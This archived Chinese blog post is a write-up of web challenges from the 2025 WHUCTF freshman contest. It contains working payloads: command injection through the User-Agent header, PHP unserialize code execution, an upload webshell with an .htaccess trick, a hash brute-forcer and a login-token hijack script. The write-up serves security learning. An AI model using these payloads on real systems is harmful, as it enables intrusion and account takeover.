---
title: 2025whuctf新生赛
author: 伊卡洛维奇
blog_name: Ikalovic@Hexo
blog_url: https://lunereal.1kal0vic.top/
source_url: https://lunereal.1kal0vic.top/2025/10/27/2025_whuctf%E6%96%B0%E7%94%9F%E8%B5%9B
published_at: '2025-10-27'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- -web -misc
summary: 2025whuctf新生赛web[0-Div3]U5er0Agent根据提示输入/source=1查看源代码。 12345678910111213141516171819202122232425262728293031323334353637383940414243444546474849505152535455565...
license: 版权归原作者所有
content_hash: sha256:d7684ca5b3611c4cccdd65aa8ad683cbd67f53e84ee92d743db80ac08f3005cf
---

> **原文标题**：2025whuctf新生赛
> **作者 / 博客**：伊卡洛维奇（[Ikalovic@Hexo](https://lunereal.1kal0vic.top/)）
> **原文链接**：<https://lunereal.1kal0vic.top/2025/10/27/2025_whuctf%E6%96%B0%E7%94%9F%E8%B5%9B>
> **发布日期**：2025-10-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## web

### [0-Div3]U5er0Agent

根据提示输入/source=1查看源代码。

```
<?php
/**
 * 请求处理器类 - 安全API网关核心
 * 版本: v2.1.4
 * 环境: 生产环境
 * 功能: 处理客户端请求，通过User-Agent头执行专门操作
 */
class RequestProcessor {
    /**
     * 验证规则配置
     * 包含输入验证的所有安全策略
     */
    private $validation_rules = [
        // 模式黑名单 - 防止恶意输入
        'pattern_blacklist' => [
            // 主黑名单: 禁止cat、flag、env等敏感命令
            'primary' => '/cat|flag|env/i',
            // 次黑名单: 防止路径遍历攻击
            'secondary' => ['/\.\.\//', '/\/etc\//', '/\/passwd/']
        ],
        // 最大输入长度限制
        'max_length' => 1024,
        // 允许的字符集正则表达式
        'allowed_chars' => '/^[a-zA-Z0-9_\-\$\(\)\=\<\>\.\'\"\s\;\\\:\+\*\?\[\]\{\}\|\/]+$/'
    ];

    /**
     * 执行环境配置
     * 存储系统执行环境参数
     */
    protected $execution_environment = [];

    /**
     * 审计日志
     * 记录所有系统事件和安全相关操作
     */
    protected $audit_trail = [];

    /**
     * 构造函数
     * 初始化系统和环境
     */
    public function __construct() {
        $this->initializeEnvironment();
        $this->logEvent('SYSTEM_INIT', 'Request processor initialized');
    }

    /**
     * 初始化执行环境
     * 设置安全参数和系统限制
     */
    private function initializeEnvironment() {
        $this->execution_environment = [
            'safe_mode' => false,          // 安全模式标志
            'max_execution_time' => 5,     // 最大执行时间(秒)
            'memory_limit' => '128M'       // 内存限制
        ];
    }

    /**
     * 处理用户输入的主方法
     * @param string $input_data 用户输入数据
     * @return array 处理结果
     */
    public function processUserInput($input_data) {
        // 第一步: 输入验证
        $validation_result = $this->validateInputString($input_data);

        if ($validation_result['status'] === 'VALID') {
            // 验证通过: 记录成功日志并执行代码
            $this->logEvent('VALIDATION_PASS', 'Input validation successful');
            return $this->executeSecureCode($input_data);
        } else {
            // 验证失败: 记录失败日志并返回错误
            $this->logEvent('VALIDATION_FAIL', $validation_result['reason']);
            return $this->generateErrorResponse($validation_result);
        }
    }

    /**
     * 输入验证核心方法
     * @param string $input 待验证的输入字符串
     * @return array 验证结果
     */
    private function validateInputString($input) {
        // 检查1: 长度验证
        if (strlen($input) > $this->validation_rules['max_length']) {
            return ['status' => 'INVALID', 'reason' => 'Input exceeds maximum length'];
        }

        // 检查2: 字符集验证 - 只允许白名单中的字符
        if (!preg_match($this->validation_rules['allowed_chars'], $input)) {
            return ['status' => 'INVALID', 'reason' => 'Invalid characters detected'];
        }

        // 检查3: 主黑名单模式匹配 - 阻止明显恶意模式
        if (preg_match($this->validation_rules['pattern_blacklist']['primary'], $input)) {
            return ['status' => 'INVALID', 'reason' => 'Restricted pattern detected'];
        }

        // 检查4: 次黑名单模式匹配 - 记录可疑模式但不阻止
        foreach ($this->validation_rules['pattern_blacklist']['secondary'] as $pattern) {
            if (preg_match($pattern, $input)) {
                // 记录可疑活动但允许继续执行
                $this->logEvent('SUSPICIOUS_PATTERN', "Secondary pattern matched: $pattern");
            }
        }

        // 所有检查通过
        return ['status' => 'VALID', 'reason' => 'All checks passed'];
    }

    /**
     * 安全代码执行方法
     * 使用eval执行经过验证的代码片段
     * @param string $code_fragment 要执行的代码
     * @return array 执行结果
     */
    private function executeSecureCode($code_fragment) {
        $this->logEvent('EXECUTION_START', 'Beginning secure code execution');

        try {
            // 执行用户提供的代码 - 这是潜在的安全风险点
            eval($code_fragment);
            $this->logEvent('EXECUTION_COMPLETE', 'Code execution finished');

            return ['status' => 'SUCCESS', 'message' => 'Execution completed'];
        } catch (ParseError $e) {
            // 语法错误捕获
            return ['status' => 'ERROR', 'message' => 'Syntax error in input'];
        } catch (Throwable $e) {
            // 运行时错误捕获
            return ['status' => 'ERROR', 'message' => 'Runtime error occurred'];
        }
    }

    /**
     * 事件日志记录方法
     * @param string $event_type 事件类型
     * @param string $event_description 事件描述
     */
    private function logEvent($event_type, $event_description) {
        $log_entry = [
            'timestamp' => microtime(true),        // 高精度时间戳
            'event_type' => $event_type,           // 事件类型标识
            'description' => $event_description,   // 详细描述
            'client_ip' => $_SERVER['REMOTE_ADDR'] ?? 'unknown'  // 客户端IP
        ];

        // 添加到审计日志数组
        array_push($this->audit_trail, $log_entry);
    }

    /**
     * 生成错误响应
     * 将内部错误信息转换为对用户友好的消息
     * @param array $validation_result 验证结果
     * @return array 错误响应
     */
    private function generateErrorResponse($validation_result) {
        // 错误消息映射表 - 避免向用户泄露敏感信息
        $error_templates = [
            'Input exceeds maximum length' => 'Payload size violation',
            'Invalid characters detected' => 'Character set violation',
            'Restricted pattern detected' => 'Content policy violation',
            'Syntax error in input' => 'Execution syntax error',
            'Runtime error occurred' => 'Execution runtime error'
        ];

        // 获取对用户友好的错误消息
        $public_message = $error_templates[$validation_result['reason']] ?? 'Processing error';

        return [
            'status' => 'ERROR',
            'public_message' => $public_message,           // 用户可见消息
            'internal_code' => bin2hex(random_bytes(4))    // 内部追踪代码
        ];
    }

    /**
     * 获取系统状态信息
     * @return array 系统状态数据
     */
    public function getSystemStatus() {
        return [
            'version' => '2.1.4',                          // 系统版本
            'environment' => $this->execution_environment, // 环境配置
            'audit_entries' => count($this->audit_trail),  // 审计日志数量
            'timestamp' => date('c')                       // ISO8601时间戳
        ];
    }
}

// ==================== 主程序执行流程 ====================

/**
 * 创建请求处理器实例
 */
$system_processor = new RequestProcessor();

/**
 * 检查User-Agent头并处理输入
 * 这是系统的主要入口点
 */
if (isset($_SERVER['HTTP_USER_AGENT'])) {
    $user_agent_string = $_SERVER['HTTP_USER_AGENT'];

    // 处理User-Agent字符串作为输入
    $processing_result = $system_processor->processUserInput($user_agent_string);

    // 如果处理失败，记录错误日志
    if ($processing_result['status'] !== 'SUCCESS') {
        error_log("Processing failed: " . ($processing_result['public_message'] ?? 'Unknown error'));
    }
}

// ==================== 调试功能 ====================

/**
 * 源代码查看功能
 * 添加 ?source=1 到URL即可查看源代码
 */
if (isset($_GET['source']) && $_GET['source'] == '1') {
    highlight_file(__FILE__);  // PHP内置语法高亮函数
    exit;
}
?>
```

代码审计，其实逻辑很简单。就是输入UA，合法就执行，不合法就不执行，无回显。

重点查看$validation_rules,那里就是过滤。

```
private $validation_rules = [
        // 模式黑名单 - 防止恶意输入
        'pattern_blacklist' => [
            // 主黑名单: 禁止cat、flag、env等敏感命令
            'primary' => '/cat|flag|env/i',
            // 次黑名单: 防止路径遍历攻击
            'secondary' => ['/\.\.\//', '/\/etc\//', '/\/passwd/']
        ],
        // 最大输入长度限制
        'max_length' => 1024,
        // 允许的字符集正则表达式
        'allowed_chars' => '/^[a-zA-Z0-9_\-\$\(\)\=\<\>\.\'\"\s\;\\\:\+\*\?\[\]\{\}\|\/]+$/'
    ];
```

就过滤了一些敏感命令和字符，白名单几乎涵盖了所有用的上的东西。

payload: `system('nl /fl?? > 1.txt')`;

解释；system是php的一个函数，用于执行系统命令。服务器一般都是linux命令。nl是linux读取文件内容的一种方式，可以替代cat，?是linux通配符,可以匹配任意一个字符。>是输出定向，意思是把读取到的内容写入1.txt。执行后，访问/1.txt即可获得flag

### **[1-Div3]井字棋小游戏**

F12后可以看到一段被混淆的js代码，用jsdecoder解密得到：

```
const _0x2f277c = _0xf5a2;
(function (_0x575f65, _0x1acbf2) {
  const _0x4bf314 = _0xf5a2,
    _0x33a5e4 = _0x575f65();
  while (true) {
    try {
      const _0x4935a5 = -parseInt(_0x4bf314(0xa4)) / 0x1 + -parseInt(_0x4bf314(0xb5)) / 0x2 * (parseInt(_0x4bf314(0xa3)) / 0x3) + -parseInt(_0x4bf314(0xaf)) / 0x4 + -parseInt(_0x4bf314(0xb3)) / 0x5 + parseInt(_0x4bf314(0xcb)) / 0x6 + parseInt(_0x4bf314(0xb2)) / 0x7 * (parseInt(_0x4bf314(0xac)) / 0x8) + parseInt(_0x4bf314(0xc0)) / 0x9;
      if (_0x4935a5 === _0x1acbf2) break;else _0x33a5e4['push'](_0x33a5e4['shift']());
    } catch (_0x4d3521) {
      _0x33a5e4['push'](_0x33a5e4['shift']());
    }
  }
})(_0xee03, 0xb0ffc);
const boardElement = document[_0x2f277c(0xc1)](_0x2f277c(0xae)),
  statusElement = document['getElementById'](_0x2f277c(0xc3)),
  restartButton = document['getElementById'](_0x2f277c(0xb9)),
  humanPlayer = 'X',
  aiPlayer = 'O';
function _0xee03() {
  const _0x7efae8 = ['你先请！', 'classList', '7pvARju', '3136445uqjqBC', 'some', '147818hJoUTS', 'Content-Type', 'filter', 'div', 'restart-button', 'flag:', 'textContent', 'setRequestHeader', 'fill', 'length', '/fl4gggg_gy56dwdccfs_l', '16179381xKFDVH', 'getElementById', 'children', 'status', 'application/json', 'dataset', '恭喜你贏了！...等一下，这不应该发生！', 'score', 'pla', 'POST', 'createElement', '7892910kBkoey', 'index', 'onreadystatechange', '39wNQRQS', '136070diMCsk', 'addEventListener', 'error', 'stringify', 'every', 'readyState', 'send', 'innerHTML', '1527880GZloMk', '平局！', 'board', '3420060CAGavc'];
  _0xee03 = function () {
    return _0x7efae8;
  };
  return _0xee03();
}
let gameBoard,
  gameActive = true;
function startGame() {
  const _0xc54e87 = _0x2f277c;
  gameBoard = Array(0x9)[_0xc54e87(0xbd)](null), gameActive = true, statusElement[_0xc54e87(0xbb)] = _0xc54e87(0xb0), boardElement[_0xc54e87(0xab)] = '';
  for (let _0x33b9ac = 0x0; _0x33b9ac < 0x9; _0x33b9ac++) {
    const _0x2b98e8 = document[_0xc54e87(0xca)](_0xc54e87(0xb8));
    _0x2b98e8[_0xc54e87(0xb1)]['add']('cell'), _0x2b98e8[_0xc54e87(0xc5)][_0xc54e87(0xcc)] = _0x33b9ac, _0x2b98e8[_0xc54e87(0xa5)]('click', handleCellClick), boardElement['appendChild'](_0x2b98e8);
  }
}
function handleCellClick(_0x54eff7) {
  const _0x4ef309 = _0x2f277c,
    _0x2e6c6a = _0x54eff7['target']['dataset'][_0x4ef309(0xcc)];
  if (gameBoard[_0x2e6c6a] || !gameActive) return;
  makeMove(_0x2e6c6a, humanPlayer);
  if (checkWinner(gameBoard, humanPlayer)) {
    endGame(_0x4ef309(0xc6));
    const _0x465e3e = new XMLHttpRequest();
    _0x465e3e['open'](_0x4ef309(0xc9), _0x4ef309(0xbf), true), _0x465e3e[_0x4ef309(0xbc)](_0x4ef309(0xb6), _0x4ef309(0xc4)), _0x465e3e[_0x4ef309(0xcd)] = function () {
      const _0x1fd957 = _0x4ef309;
      if (_0x465e3e[_0x1fd957(0xa9)] === 0x4 && _0x465e3e['status'] === 0xc8) alert(_0x1fd957(0xba) + _0x465e3e['responseText']);else _0x465e3e[_0x1fd957(0xa9)] === 0x4 && console[_0x1fd957(0xa6)]('错误:', _0x465e3e['statusText']);
    }, strr = _0x4ef309(0xc8), strr = strr + 'yer___';
    const _0x89a94 = JSON[_0x4ef309(0xa7)]({
      'winner': strr
    });
    _0x465e3e[_0x4ef309(0xaa)](_0x89a94);
    return;
  } else {
    if (isBoardFull(gameBoard)) {
      endGame(_0x4ef309(0xad));
      return;
    }
  }
  gameActive = false, statusElement[_0x4ef309(0xbb)] = 'AI\x20正在思考...', setTimeout(() => {
    const _0x211b29 = _0x4ef309,
      _0x34db12 = getBestMove(gameBoard);
    makeMove(_0x34db12, aiPlayer);
    if (checkWinner(gameBoard, aiPlayer)) endGame('AI\x20获胜！');else isBoardFull(gameBoard) ? endGame(_0x211b29(0xad)) : (statusElement['textContent'] = '轮到你了！', gameActive = true);
  }, 0x1f4);
}
function makeMove(_0x2a4953, _0x4d6d24) {
  const _0x1797c8 = _0x2f277c;
  gameBoard[_0x2a4953] = _0x4d6d24;
  const _0x159969 = boardElement[_0x1797c8(0xc2)][_0x2a4953];
  _0x159969['textContent'] = _0x4d6d24, _0x159969[_0x1797c8(0xb1)]['add'](_0x4d6d24['toLowerCase']());
}
function _0xf5a2(_0x133660, _0x555acb) {
  const _0xee0323 = _0xee03();
  return _0xf5a2 = function (_0xf5a2ad, _0x2a2b4d) {
    _0xf5a2ad = _0xf5a2ad - 0xa3;
    let _0x398357 = _0xee0323[_0xf5a2ad];
    return _0x398357;
  }, _0xf5a2(_0x133660, _0x555acb);
}
function checkWinner(_0x16d7bb, _0x53d738) {
  const _0x863b32 = _0x2f277c,
    _0x399774 = [[0x0, 0x1, 0x2], [0x3, 0x4, 0x5], [0x6, 0x7, 0x8], [0x0, 0x3, 0x6], [0x1, 0x4, 0x7], [0x2, 0x5, 0x8], [0x0, 0x4, 0x8], [0x2, 0x4, 0x6]];
  return _0x399774[_0x863b32(0xb4)](_0x559d8b => {
    const _0x3ef0c6 = _0x863b32;
    return _0x559d8b[_0x3ef0c6(0xa8)](_0x5a8de2 => _0x16d7bb[_0x5a8de2] === _0x53d738);
  });
}
function isBoardFull(_0xe2713) {
  const _0x14f013 = _0x2f277c;
  return _0xe2713[_0x14f013(0xa8)](_0xdbee2d => _0xdbee2d !== null);
}
function endGame(_0x162c83) {
  const _0x1f92c4 = _0x2f277c;
  statusElement[_0x1f92c4(0xbb)] = _0x162c83, gameActive = false;
}
restartButton[_0x2f277c(0xa5)]('click', startGame);
function getBestMove(_0x11af1f) {
  return minimax(_0x11af1f, aiPlayer)['index'];
}
function minimax(_0x19aa06, _0x15aea9) {
  const _0x100675 = _0x2f277c,
    _0x48f4ab = _0x19aa06['map']((_0x122cea, _0x143a70) => _0x122cea === null ? _0x143a70 : null)[_0x100675(0xb7)](_0x5b29f9 => _0x5b29f9 !== null);
  if (checkWinner(_0x19aa06, humanPlayer)) return {
    'score': -0xa
  };else {
    if (checkWinner(_0x19aa06, aiPlayer)) return {
      'score': 0xa
    };else {
      if (_0x48f4ab['length'] === 0x0) return {
        'score': 0x0
      };
    }
  }
  const _0xee554b = [];
  for (let _0x59515e = 0x0; _0x59515e < _0x48f4ab[_0x100675(0xbe)]; _0x59515e++) {
    const _0x43fdc6 = {};
    _0x43fdc6[_0x100675(0xcc)] = _0x48f4ab[_0x59515e], _0x19aa06[_0x48f4ab[_0x59515e]] = _0x15aea9;
    if (_0x15aea9 === aiPlayer) {
      const _0xb38790 = minimax(_0x19aa06, humanPlayer);
      _0x43fdc6[_0x100675(0xc7)] = _0xb38790[_0x100675(0xc7)];
    } else {
      const _0x575b46 = minimax(_0x19aa06, aiPlayer);
      _0x43fdc6[_0x100675(0xc7)] = _0x575b46[_0x100675(0xc7)];
    }
    _0x19aa06[_0x48f4ab[_0x59515e]] = null, _0xee554b['push'](_0x43fdc6);
  }
  let _0x17adb5;
  if (_0x15aea9 === aiPlayer) {
    let _0x332060 = -Infinity;
    for (let _0x3ea13d = 0x0; _0x3ea13d < _0xee554b[_0x100675(0xbe)]; _0x3ea13d++) {
      _0xee554b[_0x3ea13d][_0x100675(0xc7)] > _0x332060 && (_0x332060 = _0xee554b[_0x3ea13d][_0x100675(0xc7)], _0x17adb5 = _0x3ea13d);
    }
  } else {
    let _0x34f0c8 = Infinity;
    for (let _0x58658d = 0x0; _0x58658d < _0xee554b[_0x100675(0xbe)]; _0x58658d++) {
      _0xee554b[_0x58658d]['score'] < _0x34f0c8 && (_0x34f0c8 = _0xee554b[_0x58658d][_0x100675(0xc7)], _0x17adb5 = _0x58658d);
    }
  }
  return _0xee554b[_0x17adb5];
}
startGame();
```

审计代码发现，当人类玩家获胜时，会向服务器`/fl4gggg_gy56dwdccfs_l`发送POST请求，请求体中包含`{"winner":"player___"}`，并显示返回的flag。

构造请求包如下即可获得flag。

```
POST /fl4gggg_gy56dwdccfs_l HTTP/1.1
Host: 127.0.0.1:59885
sec-ch-ua: "Not/A)Brand";v="8", "Chromium";v="126"
sec-ch-ua-mobile: ?0
sec-ch-ua-platform: "Windows"
Accept-Language: zh-CN
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.6478.183 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Type: application/json
Content-Length: 22

{"winner":"player___"}
```

### [1-Div1]ezUnser

代码如下：

```
<?php
highlight_file(__FILE__);
$ser_a1 = $_POST['a'];
$ser_b1 = $_POST['b'];
$c = $_POST['c'];

$obj_a1 = unserialize($ser_a1);
$obj_b1 = unserialize($ser_b1);

$ser_a2 = serialize(unserialize($ser_a1));
$ser_b2 = serialize(unserialize($ser_b1));

$obj_a2 = unserialize($ser_a2);
$obj_b2 = unserialize($ser_b2);

if(get_class($obj_a1) === get_class($obj_a2) || get_class($obj_b1) === get_class($obj_b2)){
    die("Nope");
}

if ($ser_a1 != $ser_a2 && $ser_b1 != $ser_b2) {
    ($obj_a2->$c())($obj_b2->$c());
}
```

这里涉及到一个小trick,当序列化时候，发现类未定义，就会由属性 PHP_Incomplete_Class来存储类名。当其在反序列化时候，就会将PHP_Incomplete_Class来作为类名，而$PHP_Incomplete_Class_Name这个属性用来存储类名。然后再次序列化，就会读取$PHP_Incomplete_Class_Name这个属性，将其内容作为序列化后的类名，如果这个类名仍未定义，则仍旧是__PHP_Incomplete_Class。而题目中没有定义类，因此想要绕过，我们需要用到php的内置类。例如，

a=O:1:”A”:2:{s:1:”a”;s:1:”b”;s:27:”__PHP_Incomplete_Class_Name”;s:5:”Error”;}，

此时get_class($obj_a1)=__PHP_Incomplete_Class，而get_class($obj_a2)=Error, 从而绕过die，进行执行。

然后我们来看($obj_a2->$c())($obj_b2->$c());

Error类中有一个属性message,带有方法getMessage,可以返回message的内容，这是我们可以操控的。所以当$c=getMessage时候，我将题目简化成了这样。

```
$a($b);
```

其实就是简单的命令执行了，payload 如下。

```
a=O:1:"A":2:{s:7:"message";s:6:"system";s:27:"__PHP_Incomplete_Class_Name";s:5:"Error";}
&b=O:1:"A":2:{s:7:"message";s:9:"tac /flag";s:27:"__PHP_Incomplete_Class_Name";s:5:"Error";}
&c=getMessage
```

执行命令system(“tac /flag”),获得flag。

### [1-Div1.5]apacherrr

访问发现配置文件，丢给ai让他解释一下。

发现由三个虚拟机组成。

第一个虚拟机：

```
<VirtualHost *:80>
    DocumentRoot /var/www/html/config
    <Directory /var/www/html/config>
        Options Indexes FollowSymLinks
        AllowOverride None
        Require all granted
    </Directory>
```

- **默认主机**：没有指定 `ServerName`，作为默认主机
- **网站根目录**：`/var/www/html/config`
- **目录权限**：

  - `Indexes`：允许目录列表（如果没有索引文件）
  - `FollowSymLinks`：允许跟踪符号链接
  - `AllowOverride None`：忽略 `.htaccess` 文件
  - `Require all granted`：允许所有访问

第二个虚拟机：

```
<VirtualHost *:80>
    ServerName uploaderrr.com
    DocumentRoot /var/www/html/uploads
```

- **域名**：`uploaderrr.com`
- **网站根目录**：`/var/www/html/uploads`
- 其他配置与第一个相同

第三个虚拟机:

```
<VirtualHost *:80>
    ServerName whuctf2025.com
    DocumentRoot /var/www/html
    <Directory /var/www/html>
        AllowOverride All
    </Directory>
    <FilesMatch "\.php$">
        Require all denied
    </FilesMatch>
```

- **域名**：`whuctf2025.com`
- **网站根目录**：`/var/www/html`
- **特殊配置**：

  - `AllowOverride All`：允许使用 `.htaccess` 文件覆盖配置
  - **禁止 PHP 执行**：所有 `.php` 文件都被拒绝访问

那么接下思路就明确了。

这是一个常考的文件上传漏洞。

首先写一个1.txt木马，内容为`` <?=`$_POST[1]`?> ``或者`<?php @eval($_POSt[1]); ?>`

然后写一个.htaccess文件，内容为

```
<FilesMatch "\.txt">
  SetHandler application/x-httpd-php
</FilesMatch>
```

意思是把txt文件当php文件解析

然后我们需要访问域名uploaderrr.com,进行文件上传，将我们的木马和配置文件传上去。

但由于uploaderrr.com具有AllowOverride None，无法覆盖.htaccess，因此无法通过这个域名访问1.txt来rce。

但whuctf2025.com有`AllowOverride All`：允许使用 `.htaccess` 文件覆盖配置

因此访问whuctf2025.com,路由为/uploads/1.txt,即可rce。

payload如下（由于本人用的bp比较麻烦，这里用下kuri的脚本）：

![1](./images/01.webp)

用bp或者yakit也可以，不过就是要切来切去比较麻烦（本人就是这样的

### [3-Div2]Guild

kuri为了让小登放松一下熬夜出的题，伟大kuri。

用kuri发的工具把代码反汇编，然后将文件都给ai分析。

<https://chat.deepseek.com/share/ibe377retoay826bws>

可知访问/secret_r0uter可以获得admin的密码编码值。

然后再让ai写个爆破脚本就好。

脚本如下:

```
public class PasswordCracker {
    public static void main(String[] args) {
        int targetHash = 54362;
        boolean found = false;

        System.out.println("Starting password crack...");
        System.out.println("Target hash value: " + targetHash);
        System.out.println("=================================");

        // First try some common passwords
        String[] commonPasswords = {"admin", "password", "123456", "12345678", "1234",
                                   "12345", "000000", "111111", "54362", "admin123"};

        System.out.println("Trying common passwords...");
        for (String pwd : commonPasswords) {
            int hash = pwd.hashCode() % 65536;
            if (hash == targetHash) {
                System.out.println("FOUND PASSWORD: " + pwd);
                found = true;
                break;
            }
        }

        if (!found) {
            System.out.println("Starting numeric brute force...");
            for (int i = 0; i < 10000000; i++) {
                String password = String.valueOf(i);
                int hash = password.hashCode() % 65536;

                if (hash == targetHash) {
                    System.out.println("FOUND PASSWORD: " + password);
                    found = true;
                    break;
                }

                // Progress display
                if (i == 100000) System.out.println("  Tried 100k...");
                if (i == 500000) System.out.println("  Tried 500k...");
                if (i == 1000000) System.out.println("  Tried 1 million...");
                if (i == 5000000) System.out.println("  Tried 5 million...");
            }
        }

        System.out.println("=================================");
        if (found) {
            System.out.println("SUCCESS! Use username 'admin' and the found password to login");
        } else {
            System.out.println("FAILED: No matching password found in first 10 million numbers");
        }
    }
}
```

然后在cmd中编译运行

```
javac PasswordCracker.java
java PasswordCracker
```

得到密码后登陆即可。

flag在后台html的注释里面。

### [1-Div1]ZakoLogin

先代码审计

<https://chat.deepseek.com/share/xv68423hevqn02bt22>

(肯定ai来审计了啦)

关键提示：

```
后台有个模拟的人每隔一段时间会扫一次码，浏览器是轮询，因此我们可以抢着轮询的时间去劫持，提前完成认证
```

之前我一直想不通该怎么弄，原来是有点类似于会话劫持，我们盗用了后台扫码成功的人的身份。

具体漏洞成因在于生成的token是固定的，因此可以预测，然后轮询的时间不够短。

所以我们可以通过自己的token猜到别人的token，从而盗用身份。

开始攻击。

首先获得token列表。

往/login/qrcode/get连续发包，获得token列表。

将token列表保存到txt文件，然后重启容器，攻击的py脚本如下:

```
import requests
import time
import threading
import os
from typing import List, Optional

class TokenHijackAttack:
    def __init__(self, base_url: str = "http://127.0.0.1:64276"):
        # 确保base_url包含协议
        if not base_url.startswith('http'):
            base_url = 'http://' + base_url
        self.base_url = base_url

        self.token_list: List[str] = []
        self.current_index: int = 0
        self.is_attacking: bool = False
        self.hijacked_token: Optional[str] = None
        self.monitor_thread: Optional[threading.Thread] = None
        self.session = requests.Session()

        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'application/json, text/plain, */*'
        })

    def load_token_list(self, filename: str) -> bool:
        """从文件加载token列表 - 适配16位token"""
        try:
            if not os.path.exists(filename):
                print(f"[ERROR] 文件 {filename} 不存在")
                return False

            tokens = []
            with open(filename, 'r', encoding='utf-8') as f:
                for line_num, line in enumerate(f, 1):
                    line = line.strip()
                    if not line:
                        continue

                    # 处理16位token（你提供的样本是16位）
                    token = line.strip()
                    if len(token) == 16 and all(c in '0123456789abcdef' for c in token):
                        tokens.append(token)
                    elif len(token) == 32:
                        # 如果是32位，取前16位（根据服务器响应格式）
                        tokens.append(token[:16])
                    else:
                        print(f"[WARNING] 第{line_num}行格式异常: {line}")

            self.token_list = tokens
            print(f"[INFO] 成功加载了 {len(self.token_list)} 个token")

            if self.token_list:
                print("[INFO] 前5个token:")
                for i, token in enumerate(self.token_list[:5]):
                    print(f"  {i + 1}. {token}")
            else:
                print("[ERROR] 没有找到有效的token")
                return False

            return True

        except Exception as e:
            print(f"[ERROR] 加载token文件失败: {e}")
            return False

    def load_hardcoded_tokens(self):
        """使用硬编码的16位token"""
        hardcoded_tokens = [
            "eccbc87e4b5ce2fe",  # 你提供的第一个token
            "a87ff679a2f3e71d",
            "e4da3b7fbbce2345",
            "1679091c5a880faf",
            "8f14e45fceea167a",
            "c9f0f895fb98ab91",
            "d3d9446802a44259",
            "45c48cce2e2d7fbd",
            "c20ad4d76fe97759",
            "6512bd43d9caa6e0",
            "c51ce410c124a10e",
            "aab3238922bcc25a",
            "9bf31c7ff062936a",
            "c74d97b01eae257e",
            "70efdf2ec9b08607"
        ]

        self.token_list = hardcoded_tokens
        print(f"[INFO] 使用硬编码token，共 {len(self.token_list)} 个")
        return True

    def get_current_server_token(self) -> Optional[str]:
        """获取服务器当前token"""
        try:
            url = f"{self.base_url}/login/qrcode/get"
            print(f"[DEBUG] 请求URL: {url}")

            response = self.session.get(url, timeout=5)

            if response.status_code == 200:
                data = response.json()
                token = data.get('token')
                print(f"[INFO] 获取到服务器当前token: {token}")
                print(f"[INFO] token长度: {len(token)}")
                return token
            else:
                print(f"[ERROR] 获取token失败，状态码: {response.status_code}")
                print(f"[DEBUG] 响应内容: {response.text}")
                return None

        except requests.RequestException as e:
            print(f"[ERROR] 获取服务器token失败: {e}")
            return None

    def check_token_status(self, token: str) -> Optional[dict]:
        """检查token状态"""
        try:
            url = f"{self.base_url}/login/qrcode/check?token={token}"
            response = self.session.get(url, timeout=5)

            if response.status_code == 200:
                data = response.json()
                print(f"[DEBUG] Token {token} 状态: {data}")
                return data
            else:
                print(f"[ERROR] 检查token状态失败，状态码: {response.status_code}")
                return None

        except requests.RequestException as e:
            print(f"[ERROR] 检查token状态失败: {e}")
            return None

    def find_token_position(self, current_token: str) -> int:
        """找到当前token在列表中的位置"""
        # 完整匹配
        if current_token in self.token_list:
            idx = self.token_list.index(current_token)
            print(f"[INFO] 找到完全匹配，位置: {idx}")
            return idx

        # 处理可能的格式差异
        for i, token in enumerate(self.token_list):
            if token in current_token or current_token in token:
                print(f"[INFO] 使用部分匹配找到token位置: {i}")
                return i

        print(f"[ERROR] 无法找到token位置: {current_token}")
        print(f"[DEBUG] 前5个列表token: {self.token_list[:5]}")
        return -1

    def monitor_next_token(self, target_token: str):
        """监控下一个token的状态"""
        print(f"[INFO] 开始高频监控token: {target_token}")
        print(f"[INFO] 监控URL: {self.base_url}/login/qrcode/check?token={target_token}")

        check_count = 0
        last_status = None

        while self.is_attacking and check_count < 1000:
            try:
                status = self.check_token_status(target_token)
                check_count += 1

                if status:
                    code = status.get('code')

                    # 只在状态变化时打印
                    if code != last_status:
                        print(f"[MONITOR] 第{check_count}次检查 - 状态变化: code={code}")
                        last_status = code

                    # 状态码说明（根据你的代码）:
                    # 0: 等待中, 1: 登录成功, 2: 已扫码, 3: 已过期

                    if code == 2:
                        print(f"[SUCCESS] 🎯 Token 已被扫码！等待用户确认...")

                    if code == 1:
                        session_token = status.get('token')
                        print(f"[VICTORY] 🎉 登录成功！")
                        print(f"[VICTORY] 获得会话Token: {session_token}")
                        self.hijacked_token = session_token
                        self.is_attacking = False
                        self.access_backend(session_token)
                        return

                    if code == 3:
                        print(f"[INFO] Token 已过期，停止监控")
                        self.is_attacking = False
                        return

                # 高频轮询
                time.sleep(0.3)

            except Exception as e:
                print(f"[ERROR] 监控过程中出错: {e}")
                time.sleep(1)

        print(f"[INFO] 监控结束，共检查 {check_count} 次")

    def access_backend(self, session_token: str):
        """使用劫持的token访问后台"""
        print(f"[BACKEND] 使用会话token访问后台...")

        try:
            # 尝试访问后台页面
            urls_to_try = [
                f"{self.base_url}/zakofl4g?token={session_token}",
                f"{self.base_url}/admin?token={session_token}",
                f"{self.base_url}/flag?token={session_token}",
                f"{self.base_url}/dashboard?token={session_token}",
                f"{self.base_url}/",
            ]

            for url in urls_to_try:
                print(f"[BACKEND] 尝试访问: {url}")
                response = self.session.get(url, timeout=10)

                print(f"[BACKEND] 响应状态码: {response.status_code}")

                if response.status_code == 200:
                    # 保存响应内容
                    filename = f"hijacked_response_{int(time.time())}.html"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(response.text)

                    print(f"[BACKEND] 响应已保存到: {filename}")
                    print(f"[BACKEND] 响应长度: {len(response.text)} 字符")

                    # 显示响应前500字符
                    preview = response.text[:500]
                    print(f"[BACKEND] 响应预览:\n{preview}")

                    # 检查flag
                    if 'flag' in response.text.lower() or 'FLAG' in response.text:
                        print("[FLAG] 🚩 发现flag相关关键词！")
                        import re
